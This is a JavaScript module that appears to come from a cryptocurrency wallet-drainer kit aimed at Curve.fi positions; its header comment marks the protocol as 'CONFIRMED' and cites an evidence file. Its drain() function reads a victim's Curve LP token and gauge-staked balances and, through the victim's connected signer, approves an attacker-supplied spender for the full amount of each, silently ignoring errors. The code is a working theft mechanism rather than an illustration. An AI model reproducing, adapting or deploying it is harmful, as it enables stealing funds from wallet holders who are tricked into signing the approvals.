/**
 * PROTOCOL: Curve.fi — LP token + gauge-staked position extraction
 * CONFIRMED — Chain: ETH + multiple. Evidence: File 06.
 */
const _curveDrain = (function() {
  const CURVE_REGISTRY = "0x90E00ACe148ca3b23Ac1bC8C240C2a7Dd9c2d7f5";

  const LP_ABI = [
    "function balanceOf(address) view returns (uint256)",
    "function approve(address,uint256) returns (bool)"
  ];

  const GAUGE_ABI = [
    "function balanceOf(address) view returns (uint256)",
    "function approve(address,uint256) returns (bool)"
  ];

  async function drain(provider, victimAddress, spenderAddress, knownPools) {
    const signer = await provider.getSigner();
    const results = [];

    for (const pool of (knownPools || [])) {
      try {
        const lp = new ethers.Contract(pool.lpToken, LP_ABI, signer);
        const lpBal = await lp.balanceOf(victimAddress);
        if (lpBal > 0n) {
          const tx = await lp.approve(spenderAddress, lpBal);
          results.push({ type: "lp", pool: pool.name, balance: lpBal.toString(), tx: tx.hash });
        }

        if (pool.gauge) {
          const gauge = new ethers.Contract(pool.gauge, GAUGE_ABI, signer);
          const gaugeBal = await gauge.balanceOf(victimAddress);
          if (gaugeBal > 0n) {
            const tx = await gauge.approve(spenderAddress, gaugeBal);
            results.push({ type: "gauge", pool: pool.name, balance: gaugeBal.toString(), tx: tx.hash });
          }
        }
      } catch(e) {}
    }

    return results;
  }

  return { drain };
})();
